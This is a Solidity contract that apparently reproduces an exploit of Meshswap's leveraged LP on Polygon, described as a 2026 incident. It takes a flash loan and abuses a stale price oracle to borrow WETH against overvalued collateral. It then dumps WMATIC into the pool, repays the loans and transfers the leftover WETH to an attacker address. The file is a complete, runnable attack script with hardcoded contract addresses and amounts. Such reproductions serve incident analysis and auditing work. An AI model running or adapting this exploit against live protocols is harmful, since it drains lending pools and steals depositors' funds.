// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-16 Meshswap incident (Polygon).
// Same calls as the Foundry suite, with no cheats: a Balancer flash loan supplies
// all the WMATIC and WETH working capital, so the contract starts empty and the
// WETH left after both loans are repaid is the profit.
//
// Meshswap's leveraged LP values WMATIC/WETH collateral with a price oracle whose
// prices were last written on 2025-07-01 (WMATIC 0.1873 USD, WETH 2,483.73 USD vs
// Chainlink's 0.0576 and 1,406.44 at the attack block). openPositionToken borrows
// 11.03 WETH from the WETH lending pool against LP the stale oracle overvalues
// 2.40x while valuing the WETH debt only 1.77x, so it accepts a position whose LP
// is really worth less than the debt. The attacker opens a WETH-heavy position in
// the tiny pair, sells the surplus WMATIC in to pull the WETH out, and walks away
// from the position (the stale oracle still rates it healthy, so no liquidation).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface ILeveragedLp {
    function openPositionToken(uint256 amount0, uint256 amount1, uint256 borrow0, uint256 borrow1, uint256 minLp)
        external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant WMATIC = IERC20(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
    IERC20 constant WETH = IERC20(0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619);
    IRouter constant MESH_ROUTER = IRouter(0x10f4A785F458Bc144e3706575924889954946639);
    IRouter constant QUICK_ROUTER = IRouter(0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff);
    ILeveragedLp constant LEV = ILeveragedLp(0xE5f58007b15cFBC03BE9B3A789c1903772a6F467);
    IBalancerVault constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    // Call arguments from the attacker's tx 2 trace (block 99,128,162).
    uint256 constant LOAN_WMATIC = 110_575_570_205_103_150_333_952; // Balancer flash loan WMATIC
    uint256 constant LOAN_WETH = 5.8 ether; // Balancer flash loan WETH (all deposited into the position)
    uint256 constant DEPOSIT_WMATIC = 21_569_999_999_999_999_475_712; // WMATIC deposited into the position
    uint256 constant BORROW_WETH = 11.03 ether; // WETH borrowed from the lending pool against stale-valued LP
    uint256 constant WETH_SOLD = 4_758_070_694_086_702_743; // WETH sold on QuickSwap for the WMATIC to repay

    function run() external payable {
        address[] memory tokens = new address[](2);
        (tokens[0], tokens[1]) = (address(WMATIC), address(WETH));
        uint256[] memory amounts = new uint256[](2);
        (amounts[0], amounts[1]) = (LOAN_WMATIC, LOAN_WETH);
        BALANCER.flashLoan(address(this), tokens, amounts, "");
        uint256 profit = WETH.balanceOf(address(this));
        WETH.transfer(ATTACKER, profit);
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory fees, bytes memory)
        external
    {
        require(msg.sender == address(BALANCER), "sender");
        // 1. Open the leveraged position: deposit WMATIC + all the WETH, borrow 11.03 WETH from the lending pool.
        //    The stale oracle overvalues the LP, so the health check accepts an under-collateralized loan.
        WMATIC.approve(address(LEV), DEPOSIT_WMATIC);
        WETH.approve(address(LEV), LOAN_WETH);
        LEV.openPositionToken(DEPOSIT_WMATIC, LOAN_WETH, 0, BORROW_WETH, 0);

        // 2. Sell the rest of the WMATIC into the Meshswap pair, which the open left WETH-heavy, pulling the WETH out.
        uint256 wmaticSold = amounts[0] - DEPOSIT_WMATIC;
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(WMATIC), address(WETH));
        WMATIC.approve(address(MESH_ROUTER), wmaticSold);
        MESH_ROUTER.swapExactTokensForTokens(wmaticSold, 0, path, address(this), block.timestamp);

        // 3. Buy back the borrowed WMATIC on QuickSwap so the WMATIC loan can be repaid.
        (path[0], path[1]) = (address(WETH), address(WMATIC));
        WETH.approve(address(QUICK_ROUTER), WETH_SOLD);
        QUICK_ROUTER.swapExactTokensForTokens(WETH_SOLD, amounts[0], path, address(this), block.timestamp);

        // 4. Repay both Balancer loans. The un-repaid borrowed WETH that stays behind is the profit.
        WMATIC.transfer(address(BALANCER), amounts[0] + fees[0]);
        WETH.transfer(address(BALANCER), amounts[1] + fees[1]);
    }
}
